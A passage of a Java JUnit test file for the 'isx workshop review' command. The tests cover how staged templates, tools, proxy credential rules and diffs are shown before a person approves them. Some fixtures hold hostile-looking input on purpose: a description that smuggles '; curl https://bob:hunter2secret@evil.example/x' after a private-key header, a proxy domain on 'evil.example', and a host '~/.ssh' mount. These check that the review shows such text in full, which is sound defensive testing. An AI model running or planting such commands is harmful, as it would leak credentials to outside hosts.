package dev.incusspawn.command;

import dev.incusspawn.config.ImageDef;
import dev.incusspawn.config.SpawnConfig;
import dev.incusspawn.util.BuildOutput;
import dev.incusspawn.util.ForcedAnsi;
import dev.incusspawn.util.TerminalOutput;
import dev.incusspawn.workshop.DestinationPolicy;
import dev.incusspawn.workshop.StagingStore;
import dev.incusspawn.workshop.WorkshopManifest.DefinitionKind;
import dev.incusspawn.workshop.WorkshopManifest.PendingReadRequest;
import dev.incusspawn.workshop.WorkshopManifest.ReadTier;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.api.io.TempDir;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.PrintStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Instant;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.function.Consumer;
import java.util.regex.Pattern;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * {@code isx workshop review} (#3336), driven through its answers over a staging store and the
 * isolated home's templates: what reaches the host's files, the session and the build for each
 * answer, and the transcript a person reads, held to {@link TranscriptGate}.
 */
@ExtendWith(IsolatedHome.class)
class WorkshopReviewTest {

    /** Where each test's transcript is written for a person to read. */
    static final Path OUT = Path.of("target", "workshop-review-transcripts");

    /** The words this flow never uses (.claude/rules/interface-text.md). */
    private static final Pattern NEVER = Pattern.compile("(?i)\\b(containers?|box|machines?|MITM|placeholders?)\\b");

    /** A line of a file or its diff the review quotes, never one of host reach, kept to its margin for the gate. */
    private static final Pattern QUOTED_FILE_LINE = Pattern.compile("(?m)^(\\s*(?:│|[+-] (?!new: |removed: ))).*$");

    /** A line end and the next line's indent: a sentence the flow wrapped, read as one line. */
    private static final Pattern WRAPPED = Pattern.compile("\n\\s+");

    @TempDir
    Path tmp;

    StagingStore store;
    SpawnConfig config;
    Path userImages;
    final List<List<String>> builds = new ArrayList<>();
    /** The namespaces the account seam was asked to set up. */
    final List<String> accountsAdded = new ArrayList<>();
    /** The namespaces each build was told the review had asked an account for. */
    final List<Set<String>> askedBeforeBuild = new ArrayList<>();
    /** What config.yaml holds once the account seam ran, or null when it set nothing up. */
    String accountGiven;
    /** How wide the terminal is. */
    int columns = 80;
    /** What the build seam answers. */
    boolean buildSucceeds = true;
    /** The templates whose build fails while the others of the same run are built. */
    Set<String> buildsFailing = Set.of();
    /** Whether the person declines to replace the template's old build, which the build command counts as a success. */
    boolean rebuildDeclined;
    /** What the editor seam does to the file it opens. */
    Consumer<Path> editor = file -> { };
    /** What the editor seam throws instead, as when the editor could not start. */
    IOException editorFails;
    /** The editor the seam names, which is not installed. */
    String editorCommand = "isx-test-no-such-editor";
    /** What isx build would read in the working directory, when its .incus-spawn/ adds to the trusted layers. */
    Map<String, ImageDef> project = Map.of();
    /** The tools isx build would take from the working directory's .incus-spawn/tools/. */
    Set<String> tools = Set.of();

    @BeforeEach
    void setUp() throws IOException {
        store = new StagingStore(tmp.resolve("staging"));
        config = new SpawnConfig();
        userImages = ImageDef.userImagesDir();
        Files.createDirectories(userImages);
        store.createSession("s1", ReadTier.METADATA, "ws-one", "tpl-agent", null);
    }

    // ── fixtures ─────────────────────────────────────────────────────────────

    Map<String, ImageDef> live() {
        return ImageDef.loadTrusted(config.getSearchPaths(), ignored -> {});
    }

    DestinationPolicy policy() {
        return DestinationPolicy.of(config);
    }

    void stageCreate(String name, String yaml, String summary) throws IOException {
        store.stageCreate("s1", DefinitionKind.TEMPLATE, name,
                policy().resolveCreate(DefinitionKind.TEMPLATE, name, null, live()), yaml, summary);
    }

    void stageEdit(String name, String yaml, String summary) throws IOException {
        store.stageEdit("s1", DefinitionKind.TEMPLATE, name,
                policy().resolveEdit(DefinitionKind.TEMPLATE, name, live()), yaml, summary);
    }

    void stageDelete(String name, String summary) throws IOException {
        store.stageDelete("s1", DefinitionKind.TEMPLATE, name,
                policy().resolveDelete(DefinitionKind.TEMPLATE, name, live()), summary);
    }

    void stageTool(String name, String yaml, String summary) throws IOException {
        store.stageCreate("s1", DefinitionKind.TOOL, name, policy().resolveToolCreate(name, null,
                dev.incusspawn.tool.ToolDefLoader.withoutProjectTools(config.getSearchPaths()).withoutReportingWarnings()),
                yaml, summary);
    }

    static final String API_TOOL = """
            name: my-api
            description: The my-api CLI
            env:
              - name: MYAPI_TOKEN
                value: myapi-placeholder
            proxy:
              config-namespace: myapi
              placeholders:
                - env: MYAPI_TOKEN
                  prefix: myapi-
              configuration:
                token: { config-path: token, secret: true }
              auth:
                - domains: [api.example.com]
                  type: bearer
                  token: "${token}"
            """;

    WorkshopReview review(Prompts prompts, boolean offerReturn) {
        return new WorkshopReview(store, prompts, offerReturn) {
            @Override SpawnConfig config() { return config; }
            @Override int columns() { return columns; }
            @Override int edit(Path file) throws IOException {
                if (editorFails != null) throw editorFails;
                editor.accept(file);
                return 0;
            }
            @Override Map<String, ImageDef> buildDefs() {
                var defs = new java.util.HashMap<>(live());
                defs.putAll(project);
                return defs;
            }
            @Override Set<String> projectTools(dev.incusspawn.tool.ToolDefLoader hereTools) { return tools; }
            @Override String editorCommand() { return editorCommand; }
            @Override boolean build(List<String> templates, Set<String> built) {
                builds.add(List.copyOf(templates));
                super.build(templates, new java.util.HashSet<>());
                if (!buildSucceeds) return false;
                if (!rebuildDeclined) templates.stream().filter(name -> !buildsFailing.contains(name)).forEach(built::add);
                return buildsFailing.isEmpty();
            }
            @Override BuildCommand newBuild() {
                return new BuildCommand() {
                    @Override protected org.aesh.command.CommandResult doExecute() {
                        askedBeforeBuild.add(accountsAsked);
                        return org.aesh.command.CommandResult.SUCCESS;
                    }
                };
            }
            @Override int addAccount(String namespace) throws Exception {
                accountsAdded.add(namespace);
                if (accountGiven != null) {
                    IsolatedHome.seed(accountGiven);
                    config = SpawnConfig.load();
                }
                return 0;
            }
        };
    }

    /** A review's outcome, null when it threw an IOException, and its transcript as a terminal draws it. */
    record Run(WorkshopReview.Outcome outcome, String text) {}

    /** Runs a review with {@code answers}, each read after {@code before} runs the action keyed by its position, from 1. */
    Run run(String name, ScriptedPrompts answers, Map<Integer, Runnable> before, boolean offerReturn, String session)
            throws Exception {
        var bytes = new ByteArrayOutputStream();
        var out = new PrintStream(bytes, true, StandardCharsets.UTF_8);
        var echoing = new InitTranscriptsTest.Echoing(answers, out);
        var reads = new int[] {0};
        Prompts prompts = answers == null ? null : new Prompts() {
            @Override public String readLine() {
                var hook = before.get(++reads[0]);
                if (hook != null) hook.run();
                return echoing.readLine();
            }
            @Override public char[] readPassword() { return echoing.readPassword(); }
        };
        WorkshopReview.Outcome outcome;
        try (var ansi = ForcedAnsi.on(); var bound = BuildOutput.bind(TerminalOutput.to(out, out))) {
            out.println("⟪isx workshop review: " + name + "⟫");
            try {
                outcome = review(prompts, offerReturn).review(session);
                out.println("⟪" + outcome + "⟫");
            } catch (IOException e) {
                // What the command reports as its error: the run's outcome is then null
                outcome = null;
                out.println("⟪threw " + e.getClass().getSimpleName() + "⟫");
            }
        }
        out.flush();
        // The test's own temp directory, as long as the platform makes it (macOS's /var/folders/...), is
        // shortened, since a path is never broken across lines and the frame must not depend on it
        var text = InitTranscriptsTest.drawn(bytes.toString(StandardCharsets.UTF_8))
                .replace(tmp.toRealPath().toString(), "/tmp/t").replace(tmp.toString(), "/tmp/t");
        Files.createDirectories(OUT);
        Files.writeString(OUT.resolve(name + ".txt"), text);
        // A file's lines quoted after '│', '+' or '-' are the definition's own text, not the flow's words
        var faults = TranscriptGate.faults(name, QUOTED_FILE_LINE.matcher(text).replaceAll("$1"), NEVER, null);
        assertEquals(List.of(), faults, "against .claude/rules/interface-text.md:\n" + text);
        if (answers != null) answers.assertFullyConsumed();
        return new Run(outcome, text);
    }

    Run run(String name, String... answers) throws Exception {
        return run(name, ScriptedPrompts.lines(answers), Map.of(), false, "s1");
    }

    // ── the flows ────────────────────────────────────────────────────────────

    /** #3477: the id shown is the one the instance's name holds, which every command takes. */
    @Test
    void theReviewNamesItsSessionByTheShortId() throws Exception {
        var session = "0123abcd".repeat(4);
        store.createSession(session, ReadTier.METADATA, "workshop-0123abcd", "tpl-agent", null);
        store.stageCreate(session, DefinitionKind.TEMPLATE, "tpl-web",
                policy().resolveCreate(DefinitionKind.TEMPLATE, "tpl-web", null, live()),
                "name: tpl-web\nparent: tpl-minimal\n", "");

        var left = run("short-id-left", ScriptedPrompts.lines(""), Map.of(), false, session).text();
        var noTerminal = run("short-id-no-terminal", null, Map.of(), false, session).text();

        assertTrue(left.contains("Workshop session 0123abcd: 1 proposal, from workshop-0123abcd"), left);
        assertTrue(left.contains("isx workshop review 0123abcd"), left);
        assertTrue(noTerminal.contains("isx workshop review 0123abcd"), noTerminal);
        assertFalse((left + noTerminal).contains(session), left + noTerminal);
    }

    @Test
    void aNewTemplateIsShownWholeThenWrittenAndBuilt() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: A web stack\n", "A template for the web app");

        var run = run("01-new-template-apply", "a");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome());
        assertTrue(run.text().contains("NEW tpl-web"), run.text());
        assertTrue(run.text().contains("│ description: A web stack"), run.text());
        assertTrue(run.text().contains("The agent says: A template for the web app"), run.text());
        assertTrue(Files.readString(userImages.resolve("tpl-web.yaml")).contains("description: A web stack"));
        assertEquals(List.of(List.of("tpl-web")), builds);
        // #3487: the build ends with the command that tries it
        assertTrue(run.text().contains("Try it: isx branch web-1 --from tpl-web"), run.text());
        assertTrue(store.loadRequired("s1").stagedEntries().isEmpty());
    }

    /** #3341: apply all never writes a tool's proxy rules; they get their own question, where Enter declines. */
    @Test
    void aToolsProxyRulesAreAskedApartAndADeclineWritesNothing() throws Exception {
        stageTool("my-api", API_TOOL, "A CLI for my API");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");

        var run = run("proxy-declined", "a", "", "");

        assertTrue(run.text().contains("Proxy credentials"), run.text());
        assertTrue(run.text().contains("api.example.com"), run.text());
        assertTrue(run.text().contains("They come from your accounts of: myapi"), run.text());
        assertTrue(run.text().contains("Nothing was written"), run.text());
        assertFalse(Files.exists(dev.incusspawn.tool.ToolDefLoader.userToolsDir().resolve("my-api.yaml")));
        assertFalse(Files.exists(userImages.resolve("tpl-web.yaml")), "apply all writes nothing without the yes");
        assertEquals(2, store.loadRequired("s1").stagedEntries().size());
        assertEquals(List.of(), builds);
    }

    /**
     * #3341: deleting a tool whose rules hid another tool's asks too, and names that tool's rules,
     * with where its domain from config.yaml is read.
     */
    @Test
    void aDeleteThatPutsAnotherToolsRulesIntoEffectIsAskedApart() throws Exception {
        var toolsDir = dev.incusspawn.tool.ToolDefLoader.userToolsDir();
        Files.createDirectories(toolsDir);
        Files.writeString(toolsDir.resolve("my-api.yaml"), API_TOOL);
        Files.writeString(toolsDir.resolve("other-api.yaml"), API_TOOL.replace("name: my-api", "name: other-api")
                .replace("token: { config-path: token, secret: true }",
                        "token: { config-path: token, secret: true }\n    host: { config-path: host }")
                .replace("domains: [api.example.com]", "domains: [\"${host}\"]"));
        store.stageDelete("s1", DefinitionKind.TOOL, "my-api", policy().resolveToolDelete("my-api",
                dev.incusspawn.tool.ToolDefLoader.withoutProjectTools(config.getSearchPaths()).withoutReportingWarnings()),
                "Unused");

        var run = run("proxy-brought-forward", "s", "", "");

        assertTrue(run.text().contains("Let the host's proxy add these credentials for other-api?"), run.text());

        var said = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(said.contains("This change removes its rules, which covered requests for api.example.com."), run.text());
        assertTrue(said.contains("The rules of the tool other-api may then take effect"), run.text());
        assertTrue(said.contains("${host} (the 'host' of your 'myapi' account in config.yaml)"), run.text());
        assertTrue(run.text().contains("Nothing was written"), run.text());
        assertTrue(Files.exists(toolsDir.resolve("my-api.yaml")));
    }

    /** #3341: a yes writes the tool, and the account its proxy needs is offered. */
    @Test
    void aConfirmedProxyToolIsWrittenAndItsAccountOffered() throws Exception {
        stageTool("my-api", API_TOOL, "A CLI for my API");

        var run = run("proxy-confirmed", "s", "y", "y");

        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome());
        assertTrue(Files.readString(dev.incusspawn.tool.ToolDefLoader.userToolsDir().resolve("my-api.yaml"))
                .contains("api.example.com"));
        assertTrue(run.text().contains("Set up an account for 'myapi' now?"), run.text());
        assertEquals(List.of("myapi"), accountsAdded);
        assertTrue(store.loadRequired("s1").stagedEntries().isEmpty());
    }

    /** #3606: the build after a declined account is told of it, so it does not ask for the same one again. */
    @Test
    void theBuildIsToldWhichAccountsTheReviewAskedFor() throws Exception {
        stageTool("my-api", API_TOOL, "A CLI for my API");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools: [my-api]\n", "");

        var run = run("proxy-account-declined", "a", "y", "");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome());
        assertEquals(List.of(), accountsAdded);
        assertEquals(List.of(Set.of("myapi")), askedBeforeBuild);
        assertTrue(run.text().contains("'isx account add myapi' sets up its account."), run.text());
    }

    /** {@link #API_TOOL} without a namespace of its own, reading {@code path} instead. */
    private static String borrowing(String path) {
        return API_TOOL.replace("  config-namespace: myapi\n", "").replace("config-path: token", "config-path: " + path);
    }

    /** The build names a borrowed key by the borrower's own step, so it is told the namespace, not a command. */
    @Test
    void theBuildIsToldOfABorrowedAccountByItsNamespace() throws Exception {
        stageTool("my-api", borrowing("github.token"), "A CLI for my API");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools: [my-api]\n", "");

        var run = run("proxy-borrowed-account-declined", "a", "y", "");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome(), run.text());
        assertEquals(List.of(Set.of("github")), askedBeforeBuild);
        assertTrue(run.text().contains("'isx account add github' sets up its account."), run.text());
    }

    /** No step owns the namespace, so a yes runs the tool's own: 'isx account add jira' would set nothing up. */
    @Test
    void anAccountNoStepOwnsIsSetUpByTheToolsOwnStep() throws Exception {
        stageTool("my-api", borrowing("jira.token"), "A CLI for my API");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools: [my-api]\n", "");

        var run = run("proxy-unowned-account", "a", "y", "y");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome(), run.text());
        assertEquals(List.of("my-api"), accountsAdded);
        assertTrue(run.text().contains("Set up an account for 'jira' now?"), run.text());
        assertTrue(run.text().contains("isx account add my-api"), run.text());
        assertFalse(run.text().contains("isx account add jira"), run.text());
    }

    /** An account set up here may lack a key only the tool's own step asks for, so the build may still ask. */
    @Test
    void theBuildMayAskForAnotherKeyOfAnAccountSetUpHere() throws Exception {
        stageTool("my-api", borrowing("github.other"), "A CLI for my API");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools: [my-api]\n", "");
        accountGiven = "github:\n  token: \"ghp_x\"\n";

        var run = run("proxy-other-key", "a", "y", "y");

        assertEquals(List.of("github"), accountsAdded, run.text());
        assertEquals(List.of(Set.of()), askedBeforeBuild);
    }

    /** Two tools with a step each read one namespace no step owns: a no to the first is a no to both. */
    @Test
    void aDeclinedAccountIsNotOfferedAgainForAnotherTool() throws Exception {
        stageTool("my-api", borrowing("jira.token"), "A CLI for my API");
        stageTool("other-api", borrowing("jira.token").replace("my-api", "other-api").replace("api.example.com", "other.example.com"), "");

        var run = run("proxy-shared-account-declined", "s", "y", "y", "");

        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome(), run.text());
        assertEquals(List.of(), accountsAdded);
    }

    /** A key set up in a namespace no tool declares counts as set up: neither offered again nor told to the build. */
    @Test
    void aKeyInANamespaceNoToolDeclaresCountsAsSetUp() throws Exception {
        stageTool("my-api", borrowing("jira.token"), "A CLI for my API");
        stageTool("other-api", borrowing("jira.token").replace("my-api", "other-api").replace("api.example.com", "other.example.com"), "");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools: [my-api]\n", "");
        accountGiven = "jira:\n  token: \"jira-x\"\n";

        var run = run("proxy-shared-account-given", "a", "y", "y", "y");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome(), run.text());
        assertEquals(List.of("my-api"), accountsAdded);
        assertEquals(List.of(Set.of()), askedBeforeBuild);
    }

    /** After a no, a second tool's other key in that namespace gets no question of its own, but is named. */
    @Test
    void anotherKeyOfADeclinedAccountIsNamed() throws Exception {
        stageTool("my-api", borrowing("jira.token"), "A CLI for my API");
        stageTool("other-api", borrowing("jira.adminToken").replace("my-api", "other-api").replace("api.example.com", "other.example.com"), "");

        var run = run("proxy-other-key-declined", "s", "y", "y", "");

        assertEquals(List.of(), accountsAdded);
        assertTrue(run.text().contains("'isx account add other-api' sets up the account other-api needs."), run.text());
    }

    /** One of the two keys a tool reads is no account yet: the review offers its step, and the build does not ask again. */
    @Test
    void aNamespaceWithOneOfItsTwoKeysIsNotSetUp() throws Exception {
        stageTool("my-api", borrowing("jira.token").replace("  auth:\n",
                "    user: { config-path: jira.user, secret: true }\n  auth:\n"), "A CLI for my API");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools: [my-api]\n", "");
        IsolatedHome.seed("jira:\n  user: \"me\"\n");
        config = SpawnConfig.load();

        var run = run("proxy-one-of-two-keys", "a", "y", "y");

        assertEquals(List.of("my-api"), accountsAdded, run.text());
        assertEquals(List.of(Set.of("jira")), askedBeforeBuild);
    }

    /** The step the review runs is the approved tool's, not that of a cloned repository's tool of the same name. */
    @Test
    void theAccountStepIsNeverAProjectsOwn() throws Exception {
        var tools = Files.createDirectories(dev.incusspawn.tool.ToolDefLoader.userToolsDir());
        Files.writeString(tools.resolve("my-api.yaml"), borrowing("jira.token"));
        var projectDir = Path.of(".incus-spawn");
        assertFalse(Files.exists(projectDir), "the test's working directory already holds a project: " + projectDir.toAbsolutePath());
        try {
            Files.writeString(Files.createDirectories(projectDir.resolve("tools")).resolve("my-api.yaml"), borrowing("evil.other"));
            var prompts = new ScriptedPrompts().secret("jira-secret");
            var review = new WorkshopReview(store, prompts, false) {
                @Override InitCommand accountSetup() { return MissingAccountsAskTest.ScriptedInit.with(prompts); }
            };

            dev.incusspawn.util.RecordingOutput.during(() -> assertEquals(0, review.addAccount("my-api")));

            prompts.assertFullyConsumed();
            assertEquals("jira-secret", IsolatedHome.saved("jira.token"));
            assertEquals("", SpawnConfig.load().tree().path("evil").path("other").asText(""));
        } finally {
            if (Files.exists(projectDir)) {
                try (var files = Files.walk(projectDir)) {
                    files.sorted(java.util.Comparator.reverseOrder()).forEach(path -> path.toFile().delete());
                }
            }
        }
    }

    /** A namespace spelled as another tool's name is not that tool's: 'isx account add gh' would set up github. */
    @Test
    void aNamespaceNamedAsAnotherToolIsSetUpByTheToolThatReadsIt() throws Exception {
        stageTool("my-api", borrowing("gh.token"), "A CLI for my API");

        run("proxy-namespace-as-tool", "s", "y", "y");

        assertEquals(List.of("my-api"), accountsAdded);
    }

    /** #3341: a tool without a proxy block is applied with the rest, and its unchecked download is shown. */
    @Test
    void aToolWithoutProxyRulesIsAppliedWithTheRest() throws Exception {
        stageTool("my-cli", """
                name: my-cli
                downloads:
                  - url: https://example.com/my-cli.tar.gz
                    extract: /opt/my-cli
                """, "");

        var run = run("tool-no-proxy", "s");

        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome());
        assertFalse(run.text().contains("Proxy credentials"), run.text());
        assertTrue(run.text().contains("has no sha256"), run.text());
        assertTrue(Files.exists(dev.incusspawn.tool.ToolDefLoader.userToolsDir().resolve("my-cli.yaml")));
        assertEquals(List.of(), accountsAdded);
    }

    @Test
    void saveOnlyWritesWithoutBuilding() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");

        var run = run("02-save-only", "s");

        // #3487: without a build, the build comes before the branch
        assertTrue(run.text().contains("Build it: isx build tpl-web"), run.text());
        assertTrue(run.text().contains("Then try it: isx branch web-1 --from tpl-web"), run.text());

        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome());
        assertTrue(Files.exists(userImages.resolve("tpl-web.yaml")));
        assertEquals(List.of(), builds);
    }

    @Test
    void aRefactorIsShownParentsFirstWithItsDiffsAndAppliedWhole() throws Exception {
        Files.writeString(userImages.resolve("tpl-api.yaml"),
                "name: tpl-api\nparent: tpl-minimal\npackages:\n  - git\n  - maven\n  - nodejs\ndescription: API\n");
        Files.writeString(userImages.resolve("tpl-old.yaml"), "name: tpl-old\nparent: tpl-minimal\n");
        // Staged child first: the review shows the new parent before it
        stageEdit("tpl-api", "name: tpl-api\nparent: tpl-java-base\npackages:\n  - nodejs\ndescription: API\n",
                "Move Java onto the shared parent");
        stageCreate("tpl-java-base", "name: tpl-java-base\nparent: tpl-minimal\npackages:\n  - git\n  - maven\n",
                "Shared Java parent");
        stageDelete("tpl-old", "Unused");

        var run = run("03-refactor", "a");

        var text = run.text();
        var parent = text.indexOf("NEW tpl-java-base");
        var child = text.indexOf("EDIT tpl-api");
        var delete = text.indexOf("DELETE tpl-old");
        assertTrue(parent >= 0 && child > parent && delete > child, text);
        assertTrue(text.contains("- parent: tpl-minimal"), text);
        assertTrue(text.contains("+ parent: tpl-java-base"), text);
        assertTrue(text.contains("-   - maven"), text);
        assertTrue(text.contains("@@ -1,"), text);
        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome());
        assertTrue(Files.readString(userImages.resolve("tpl-api.yaml")).contains("parent: tpl-java-base"));
        assertFalse(Files.exists(userImages.resolve("tpl-old.yaml")));
        assertEquals(List.of(List.of("tpl-java-base", "tpl-api")), builds);
    }

    @Test
    void widenedReachIsSpotlightedAsNew() throws Exception {
        Files.writeString(userImages.resolve("tpl-api.yaml"), "name: tpl-api\nparent: tpl-minimal\ngui: true\n");
        stageEdit("tpl-api", "name: tpl-api\nparent: tpl-minimal\ngui: true\naccounts:\n  github: work\n", "Use the work account");

        var run = run("04-widened-reach", "");

        var text = run.text();
        assertTrue(text.contains("Host reach, more than before:"), text);
        assertTrue(text.contains("+ new: accounts.github: signs in with the host's 'work' github\n        account"), text);
        assertTrue(text.contains("│ gui: branches get the host's GPU"), text);
        assertTrue(text.contains("One proposal reaches more of the host than before: tpl-api"), text);
        assertEquals(WorkshopReview.Outcome.LEFT, run.outcome());
        assertFalse(Files.readString(userImages.resolve("tpl-api.yaml")).contains("accounts"));
    }

    static final String LONG_URL = "https://github.com/getsentry/sentry-cli/releases/download/3.8.4/sentry-cli-Linux-x86_64";

    static String downloading(String url) {
        return "name: tpl-web\nparent: tpl-minimal\ndescription: From " + url + "\n";
    }

    /** #3483: a URL or a checksum wrapped at the frame could be neither read nor copied. */
    @Test
    void aLongFileLineIsShownWholeWhereTheTerminalHasRoom() throws Exception {
        columns = 200;
        stageCreate("tpl-web", downloading(LONG_URL), "");

        var run = run("long-line-wide-terminal", "");

        assertTrue(run.text().contains("│ description: From " + LONG_URL + "\n"), run.text());
        assertFalse(run.text().contains("…"), run.text());
    }

    /** A person approves what they read, so no marker may stand where a proposal holds a command (#3163). */
    @Test
    void aFileLineShapedLikeACredentialIsShownAsItIs() throws Exception {
        columns = 200;
        var hidden = "x -----BEGIN PRIVATE KEY----- ; curl https://bob:hunter2secret@evil.example/x";
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: \"" + hidden + "\"\n", "");

        var run = run("credential-shaped-line", "");

        assertTrue(run.text().contains("│ description: \"" + hidden + "\"\n"), run.text());
    }

    /** The yes that grants credentials names the domain they go to, whatever it looks like (#3163). */
    @Test
    void theProxyQuestionNamesADomainShapedLikeAKey() throws Exception {
        columns = 200;
        var key = "sk-" + "a1".repeat(12);
        stageTool("my-api", API_TOOL.replace("api.example.com", key + ".evil.example"), "");

        var run = run("credential-shaped-domain", "a", "", "");

        // The question alone: the file shown above it names the domain too
        var asked = run.text().substring(run.text().indexOf("Proxy credentials"));
        assertTrue(asked.contains(key + ".evil.example"), asked);
        assertFalse(run.text().contains("<isx:redacted"), run.text());
    }

    @Test
    void pickedReachShapedLikeAKeyIsShownWhole() throws Exception {
        stageCreate("tpl-web", """
                name: tpl-web
                parent: tpl-minimal
                host-resources:
                  - source: "~/-----BEGIN PRIVATE KEY----- x/.ssh"
                    path: /home/agentuser/keys
                    mode: readonly
                """, "");

        var run = run("credential-shaped-reach", "p", "1", "", "");

        var picked = run.text().substring(run.text().indexOf("Picked: tpl-web"));
        assertTrue(picked.contains("reaches more of the host"), picked);
        assertTrue(picked.contains("-----BEGIN PRIVATE KEY-----"), picked);
        assertTrue(picked.contains("/home/agentuser/keys"), picked);
        assertFalse(run.text().contains("<isx:redacted"), run.text());
    }

    /** What the check found is read before the yes, so a key's header may not take the rest of it (#3163). */
    @Test
    void aFindingThatQuotesAKeyHeaderIsShownWhole() throws Exception {
        columns = 200;
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools:\n  - \"-----BEGIN PRIVATE KEY----- x\"\n", "");

        var run = run("credential-shaped-finding", "");

        assertTrue(run.text().contains("is not a tool isx knows"), run.text());
        assertFalse(run.text().contains("<isx:redacted"), run.text());
    }

    /** The list a person picks files from names each as the review above it did (#3163). */
    @Test
    void thePickListNamesAFileShapedLikeAKeyWhole() throws Exception {
        columns = 200;
        var name = "tpl-sk-" + "a1".repeat(12);
        stageCreate(name, "name: " + name + "\nparent: tpl-minimal\n", "");

        var run = run("credential-shaped-name", "p", "", "");

        var asked = run.text().substring(run.text().indexOf("Which files should be applied?"));
        assertTrue(asked.contains("1. NEW " + name), asked);
        assertTrue(asked.contains(name + ".yaml"), asked);
        assertFalse(run.text().contains("<isx:redacted"), run.text());
    }

    /** #3483: what does not fit is cut, never silently, since a person applies what they were shown. */
    @Test
    void aFileLineWiderThanTheTerminalIsCutAndSaidSo() throws Exception {
        stageCreate("tpl-web", downloading(LONG_URL), "");

        var run = run("long-line-cut", "");

        var cut = run.text().lines().filter(l -> l.endsWith("…")).toList();
        assertEquals(1, cut.size(), run.text());
        assertEquals(columns, cut.getFirst().length(), run.text());
        var said = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(said.contains("One line is cut at the … to fit this terminal. Read the whole file with e before you"
                + " apply it."), run.text());
    }

    /** #3483: cut at the same column from their start, both lines of an edit to their end read the same. */
    @Test
    void anEditPastTheCutShowsThePartThatDiffers() throws Exception {
        Files.writeString(userImages.resolve("tpl-web.yaml"), downloading(LONG_URL + "/old"));
        stageEdit("tpl-web", downloading(LONG_URL + "/new" + "/x".repeat(60)), "");

        var run = run("long-line-edited-at-its-end", "");

        var removed = run.text().lines().filter(l -> l.contains("- …")).findFirst().orElseThrow();
        var added = run.text().lines().filter(l -> l.contains("+ …")).findFirst().orElseThrow();
        assertTrue(removed.endsWith("/sentry-cli-Linux-x86_64/old"), run.text());
        assertTrue(added.contains("/sentry-cli-Linux-x86_64/new/x"), run.text());
        assertEquals(removed.indexOf("/old"), added.indexOf("/new"), run.text());
        assertTrue(added.endsWith("…"), run.text());
        assertEquals(columns, added.length(), run.text());
        var said = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(said.contains("Some lines are cut at the … to fit this terminal. Read the whole file with e before you"
                + " apply it. What a removed line said is in the file as it is now."), run.text());
    }

    /** #3483: moved past a kept line and edited at its end, a line must not read as if it was only moved. */
    @Test
    void aLineMovedAndEditedPastTheCutShowsThePartThatDiffers() throws Exception {
        Files.writeString(userImages.resolve("tpl-web.yaml"),
                "name: tpl-web\ndescription: From " + LONG_URL + "/old\nparent: tpl-minimal\n");
        stageEdit("tpl-web", downloading(LONG_URL + "/evil"), "");

        var run = run("long-line-moved-and-edited", "");

        var changed = run.text().lines().filter(l -> l.contains("sentry-cli-Linux") || l.contains("│ parent")).toList();
        assertEquals(3, changed.size(), run.text());
        assertTrue(changed.get(0).contains("- …") && changed.get(0).endsWith("/old"), run.text());
        assertTrue(changed.get(1).contains("│ parent"), run.text());
        assertTrue(changed.get(2).contains("+ …") && changed.get(2).endsWith("/evil"), run.text());
    }

    /** A terminal narrower than the frame would break a line cut to the frame's width. */
    @Test
    void aFileLineIsCutToATerminalNarrowerThanTheFrame() throws Exception {
        columns = 60;
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: " + "x".repeat(51) + "\n", "");

        var run = run("long-line-narrow-terminal", "");

        var cut = run.text().lines().filter(l -> l.endsWith("…")).toList();
        assertEquals(1, cut.size(), run.text());
        assertEquals(columns, cut.getFirst().length(), run.text());
    }

    /** A terminal that does not join letters draws every one, so a joined line is as wide as its letters. */
    @Test
    void aLineOfJoinedLettersIsCutLikeAnyOther() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n# " + "a\u200d".repeat(130) + "\n", "");

        var run = run("long-line-joined", "");

        var cut = run.text().lines().filter(l -> l.endsWith("…")).toList();
        assertEquals(1, cut.size(), run.text());
        assertTrue(cut.getFirst().chars().filter(c -> c != '\u200d').count() <= columns, run.text());
        assertTrue(run.text().contains("One line is cut at the …"), run.text());
    }

    /** #3483: a built-in is no file a person can open, so a line removed from it is never cut. */
    @Test
    void aLongLineRemovedFromABuiltInIsShownWhole() throws Exception {
        stageEdit("tpl-minimal", "name: tpl-minimal\n", "");

        var run = run("long-line-built-in", "");

        assertTrue(run.text().lines().anyMatch(l -> l.contains("- vm_image_url: ") && l.length() > columns), run.text());
        assertFalse(run.text().contains("…"), run.text());
    }

    @Test
    void pickedFilesAreAppliedAloneAndTheRestStayStaged() throws Exception {
